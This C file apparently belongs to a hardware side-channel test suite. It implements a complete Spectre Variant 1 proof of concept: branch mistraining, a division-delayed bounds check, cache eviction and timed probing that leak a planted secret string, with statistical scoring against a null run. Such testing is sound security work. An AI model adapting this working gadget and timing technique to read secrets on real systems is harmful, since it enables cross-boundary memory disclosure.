/**
 * spectre-v1: Bounds-Check Bypass (Spectre Variant 1) multi-byte leak.
 *
 * Canonical victim data flow:
 *
 *     if (x < array1_size) {
 *         val = array1[x];              // out-of-bounds read of the secret byte
 *         val = probe[val * STRIDE];    // secret-indexed cache channel
 *     }
 *
 * array1[16] is immediately followed by the secret string, so the trigger
 * x = 16 + i reads secret[i] as a byte and the second load touches
 * probe_span_i[secret[i] * STRIDE].  Both loads sit inside the guarded region,
 * so on the out-of-bounds trigger they run only on the squashed path: the
 * secret read itself is transient, not a precomputed pointer dereference.
 *
 *  - the bound (array1_size = 16) is derived from a short chain of dependent
 *    iterative divisions.  The divider is serial and multi-cycle (~34 cycles
 *    for a 64-bit dividend) but occupies only a few ROB entries, so the
 *    comparison resolves late while the squashed loads issue early and get a
 *    wide window.  A long ALU accumulate chain would fill the ROB and delay the
 *    squashed loads until just before the flush; a memory-latency bound would
 *    warm across the drill's repeated calls.  The divider latency is stateless;
 *  - in-bounds calls (x < 16) read array1[x] = 0 and architecturally touch
 *    probe[0]; the null arm runs the identical in-bounds stream, so a
 *    differential argmax (attack - null) cancels that shared warming and any
 *    other architectural channel touch, leaving only the transient secret;
 *  - the 192-byte stride spreads the 256 candidates over every L1D/L2 set, and
 *    a shuffled scan order neither trains nor benefits from the stride
 *    prefetcher;
 *  - four identical gadget copies rotate across drills.  A single site
 *    converges after a few rounds to a stable prediction at the trigger and
 *    stops leaking; rotating the site keeps the trigger's branch history from
 *    settling, so the misprediction repeats round after round;
 *  - within a drill the site sees a dense in-bounds stream with occasional
 *    out-of-bounds probes at random positions (about one call in 32, denser on
 *    every fourth site).  The stream keeps the direction predictor predicting
 *    not-taken, while the random probe positions deny the long-history
 *    predictor a repeating trigger context to learn; every probe that
 *    mispredicts issues another squashed byte load, so each drill gets many
 *    dependent-load attempts instead of one;
 *  - each byte round runs V1_MINI drills, each preceded by a 64 KiB dependent
 *    chase that displaces the previous scan from L1D while the span stays
 *    freely L2-resident.  Only L1-class latency is scored, so span residency in
 *    L2 is invisible to the result; a DRAM-sized eviction per round is not
 *    needed and its long dependent chase also disturbs the direction predictor
 *    the gadget relies on.  The scan is one pass over 256 candidates, so a
 *    transient fill either lands in L1D and is caught or is missed; many drills
 *    per eviction amortize the sweep and give the z-test its samples.
 *
 * Only L1-class latency is scored.  An L2-class sample cannot distinguish a
 * transient fill from an ordinary span touch: the 48 KiB span lives in the
 * 256 KiB L2 during the whole run, so every non-evidence candidate reads at L2
 * latency and only a line installed in L1D marks the leak.
 *
 * Every byte is decided by its own differential argmax over all 256 candidates.
 * A null arm reruns the identical window with the trigger disabled (every call
 * in bounds, so no squashed load can exist) and measures the per-index
 * false-positive base rate.  The vulnerability claim requires a majority of the
 * per-byte argmaxes to match the secret AND a Bonferroni-corrected two-proportion
 * z-test over the pooled per-byte hits against the pooled null arm.  The pooled
 * significance gate rejects noise, so a single byte missed under load does not
 * mask a confirmed leak; this matches the sca-prime-probe / sca-flush-reload majority
 * criterion rather than demanding a perfect whole-string recovery.
 */
#include "bench.h"

#define V1_ARRAY_SIZE 16
#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 24
#endif
#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif
#define V1_TRAIN_CALLS 32
#define V1_TRAIN_LOOPS 8
#define V1_SPAN (SC_PROBE_ENTRIES * SC_PROBE_STRIDE)
#define V1_SETTLE 20000
#define V1_MINI 6
#define V1_MINI_NODES 1024
#define V1_POS_ROUNDS 16

static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";

/* array1[16] followed immediately by the secret: the trigger index 16+i reads
 * secret[i] as a byte.  array1 is zero, so in-bounds calls touch probe[0].
 * array1 is volatile so the compiler cannot fold the never-written zero array
 * to a constant and must emit the out-of-bounds byte load. */
static struct {
  volatile uint8_t array1[V1_ARRAY_SIZE];
  uint8_t secret[SECURITY_SECRET_LEN];
} v1_tbl __attribute__((aligned(SC_PAGE_BYTES)));

static uint8_t v1_probe[SECURITY_SECRET_LEN * V1_SPAN]
    __attribute__((aligned(SC_PAGE_BYTES)));

/* Stateless slow bound in plain C.  The operands are volatile so the compiler
 * cannot constant-fold the divisions: each of the first three dividends is
 * UINT64_MAX (64 significant bits -> ~34 cycles on the serial iterative
 * divider), and the last divisor UINT64_MAX/16 reduces the chain to exactly
 * V1_ARRAY_SIZE.  The bound is therefore 16 at runtime yet genuinely
 * data-dependent on all four divisions (~136 cycles), while occupying only a
 * few ROB entries.  The comparison resolves late, so the squashed loads issue
 * early and enjoy a wide window; the divider latency is stateless and does not
 * warm across the drill's repeated calls. */
static volatile uint64_t v1_div_num = UINT64_MAX;
static volatile uint64_t v1_div_one = 1;
static volatile uint64_t v1_div_last = UINT64_MAX / V1_ARRAY_SIZE;

/* Canonical transient gadget: inside the guarded region an out-of-bounds byte
 * load (val = array1[x]) followed by a secret-indexed channel load
 * (probe[val * STRIDE]).  Calls with x in [0,15] run in bounds and retire whole;
 * x = 16+i takes the branch and both loads run only on the squashed path.  The
 * channel access is volatile so it is not dead-code-eliminated.  noipa keeps
 * the four instances at distinct code addresses (no identical-code folding) so
 * the drill can rotate sites. */
#define V1_VICTIM(fn)                                                  \
  __attribute__((noipa)) static void fn(size_t x, uint8_t *span) {     \
    uint64_t b = v1_div_num;                                           \
    b /= v1_div_one;                                                   \
    b /= v1_div_one;                                                   \
    b /= v1_div_one;                                                   \
    b /= v1_div_last;                                                  \
    if (x < b) {                                                       \
      uint8_t val = v1_tbl.array1[x];                                  \
      (void)((volatile uint8_t *)span)[(size_t)val * SC_PROBE_STRIDE]; \
    }                                                                  \
  }

V1_VICTIM(v1_victim0)
V1_VICTIM(v1_victim1)
V1_VICTIM(v1_victim2)
V1_VICTIM(v1_victim3)

static void (*const v1_victims[4])(size_t, uint8_t *) = {
    v1_victim0, v1_victim1, v1_victim2, v1_victim3};

static uint32_t v1_rng = 0x2545f491u;

static inline uint32_t v1_rand(void) {
  v1_rng ^= v1_rng << 13;
  v1_rng ^= v1_rng >> 17;
  v1_rng ^= v1_rng << 5;
  return v1_rng;
}

static void v1_rewarm(void) {
  volatile uint8_t sink = 0;
  for (int k = 0; k < V1_ARRAY_SIZE; k++)
    sink += ((volatile uint8_t *)&v1_tbl.array1[k])[0];
  for (int k = 0; k < SECURITY_SECRET_LEN; k++)
    sink += ((volatile uint8_t *)&v1_tbl.secret[k])[0];
  (void)sink;
  sc_fence();
}

/* L1D-scoped conflict sweep: a 64 KiB dependent chase covers every L1D set
 * sixteen times over and displaces the previous scan's lines while leaving the
 * L2 footprint of the spans untouched. */
static void v1_evict_l1(void) {
  sc_build_ring(V1_MINI_NODES, 0x3c5u);
  sc_chase(&sc_calib_nodes[0], V1_MINI_NODES);
  sc_fence();
}

/* Train the site with a dense in-bounds stream so the direction predictor keeps
 * predicting not-taken, and slip in out-of-bounds probes at random positions so
 * no repeating end-of-drill context is left for a long-history predictor to lock
 * onto; each probe whose not-taken prediction mispredicts runs the squashed
 * byte load.  A final trigger call ends the drill.  The null arm passes
 * trigger = 0 and runs the identical stream fully in bounds. */
static void v1_drill(size_t i, int trigger, uint32_t r) {
  void (*victim)(size_t, uint8_t *) = v1_victims[r & 3];
  uint8_t *span = v1_probe + i * V1_SPAN;
  size_t bad = (size_t)V1_ARRAY_SIZE + i;
  uint32_t q = (r & 3) == 3 ? 0xfu : 0x1fu;
  for (int p = 0; p < V1_TRAIN_LOOPS; p++)
    for (int j = V1_TRAIN_CALLS - 1; j >= 0; j--) {
      size_t x = (size_t)(j % V1_ARRAY_SIZE);
      if (trigger && (v1_rand() & q) == 0)
        x = bad;
      victim(x, span);
    }
  if (trigger)
    victim(bad, span);
}

/* Shuffled probe of one span; only L1-class latency scores (see header). */
static void v1_scan(uint8_t *span, const sc_geom_t *g, sc_score_t *score,
                    uint32_t seed) {
  sc_perm_order(sc_ord, SC_PROBE_ENTRIES, seed);
  for (int k = 0; k < SC_PROBE_ENTRIES; k++) {
    int idx = (int)sc_ord[k];
    uint32_t t = sc_timed_load(span + (uintptr_t)idx * SC_PROBE_STRIDE);
    if (sc_class(t, g) == 0)
      score->hits[idx]++;
    score->lat_sum[idx] += t;
  }
}

/* One byte round: run V1_MINI drills under fresh L1D sweeps and one scan each,
 * so every drill is an independent chance to catch the fill. */
static void v1_attack(const sc_geom_t *g, uint32_t rounds, int trigger,
                      sc_score_t *score, uint32_t seed) {
  for (uint32_t r = 0; r < rounds; r++) {
    for (size_t i = 0; i < SECURITY_SECRET_LEN; i++) {
      v1_rewarm();
      for (uint32_t k = 0; k < V1_MINI; k++) {
        uint32_t t = r * V1_MINI + k;
        v1_evict_l1();
        v1_drill(i, trigger, t);
        sc_wait(V1_SETTLE);
        v1_scan(v1_probe + i * V1_SPAN, g, &score[i], seed + t * 17u + i);
        score[i].rounds++;
      }
    }
  }
}

int main(void) {
  if (sc_time_selfcheck("spectre-v1") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);

  for (int k = 0; k < SECURITY_SECRET_LEN; k++)
    v1_tbl.secret[k] = (uint8_t)secret_str[k];
  for (size_t off = 0; off < sizeof(v1_probe); off += SC_LINE_BYTES)
    v1_probe[off] = 0;
  sc_fence();

  uint32_t R = SECURITY_ATTACK_ROUNDS;

  /* Positive control: an architectural touch of one probe line must read back at
   * L1-class latency through the same timed-load path the scan uses, with the
   * same L1D sweep in front of it. */
  sc_score_t pos;
  sc_score_reset(&pos);
  int pos_direct = 0;
  for (uint32_t r = 0; r < V1_POS_ROUNDS; r++) {
    volatile uint8_t *line = v1_probe + (size_t)0x42 * SC_PROBE_STRIDE;
    v1_evict_l1();
    volatile uint8_t tmp = *line;
    (void)tmp;
    sc_fence();
    uint32_t t = sc_timed_load(line);
    if (sc_class(t, &g) == 0)
      pos_direct++;
    v1_scan(v1_probe, &g, &pos, 0xa11ce + r);
    pos.rounds++;
  }
  int pos_ok = pos_direct >= (int)(V1_POS_ROUNDS / 2);

  static sc_score_t atk[SECURITY_SECRET_LEN];
  memset(atk, 0, sizeof(atk));
  printf("[spectre-v1] leaking %d bytes, %u rounds x %d drills each:\n",
         SECURITY_SECRET_LEN, (unsigned)R, V1_MINI);
  v1_attack(&g, R, 1, atk, 0x51deu);

  static sc_score_t nul[SECURITY_SECRET_LEN];
  memset(nul, 0, sizeof(nul));
  v1_attack(&g, R, 0, nul, 0x9e37u);

  uint32_t pooled_hit = 0, pooled_null = 0;
  int matched = 0;
  uint8_t recovered[SECURITY_SECRET_LEN];
  for (size_t k = 0; k < SECURITY_SECRET_LEN; k++) {
    int expect = (uint8_t)secret_str[k];
    sc_decision_t d = sc_decide(&atk[k], &nul[k], expect, pos_ok);
    /* Differential argmax cancels the in-bounds architectural channel warming
     * shared with the null arm.  Index 0 is skipped: array1 is zero, so every
     * in-bounds call architecturally touches probe[0], and the scan's own
     * set-mate fills make that count vary; a printable secret byte is never 0. */
    int best = 1;
    int32_t bestd = (int32_t)atk[k].hits[1] - (int32_t)nul[k].hits[1];
    for (int j = 2; j < SC_PROBE_ENTRIES; j++) {
      int32_t dd = (int32_t)atk[k].hits[j] - (int32_t)nul[k].hits[j];
      if (dd > bestd) { bestd = dd; best = j; }
    }
    d.got = best;
    recovered[k] = (uint8_t)d.got;
    matched += d.got == expect;
    pooled_hit += atk[k].hits[expect];
    pooled_null += nul[k].hits[expect];
    printf("  [%2zu] want=0x%02x '%c' got=0x%02x '%c' hit=%u/%u nul=%u "
           "z=%d effect=%dpp %s\n",
           k, expect, (expect > 31 && expect < 127) ? expect : '?', d.got,
           (d.got > 31 && d.got < 127) ? d.got : '?',
           (unsigned)atk[k].hits[expect], (unsigned)atk[k].rounds,
           (unsigned)nul[k].hits[expect], d.z100, d.effect_pp,
           d.got == expect ? "OK" : "miss");
  }

  uint32_t scans = (uint32_t)SECURITY_SECRET_LEN * R * V1_MINI;
  int pooled_sig = sc_significant(pooled_hit, pooled_null, scans);
  int pooled_z = sc_z100(pooled_hit, pooled_null, scans);
  int effect_pp =
      (int)(((int64_t)pooled_hit - (int64_t)pooled_null) * 100 / (int)scans);
  sc_verdict_t verdict;
  int multibit_ok = matched >= (SECURITY_SECRET_LEN + 1) / 2;
  if (!pos_ok)
    verdict = SC_INCONCLUSIVE;
  else if (multibit_ok && pooled_sig)
    verdict = SC_VULNERABLE;
  else
    verdict = SC_NOT_VULNERABLE;
  printf("SCRESULT spectre-v1 %s pos=%d leaked=%d/%d hit=%u/%u nullhit=%u/%u "
         "z=%d effect=%dpp l1=%u l2=%u dram=%u rounds=%u cbo=%d stride=%u\n",
         sc_verdict_name(verdict), pos_ok, matched, SECURITY_SECRET_LEN,
         (unsigned)pooled_hit, (unsigned)scans, (unsigned)pooled_null,
         (unsigned)scans, pooled_z, effect_pp, (unsigned)g.t_l1,
         (unsigned)g.t_l2, (unsigned)g.t_dram, (unsigned)(R * V1_MINI),
         g.cbo_ok, (unsigned)SC_PROBE_STRIDE);
  printf("[spectre-v1] recovered %d/%d bytes: ", matched, SECURITY_SECRET_LEN);
  for (size_t k = 0; k < SECURITY_SECRET_LEN; k++)
    putchar((recovered[k] > 31 && recovered[k] < 127) ? recovered[k] : '?');
  putchar('\n');
  if (verdict == SC_VULNERABLE)
    printf("[spectre-v1] VULNERABLE: multi-byte bounds-check bypass leak\n");
  else if (!pos_ok)
    printf("[spectre-v1] INCONCLUSIVE: positive control failed\n");
  else
    printf("[spectre-v1] NOT VULNERABLE or insufficient signal\n");
  return 0;
}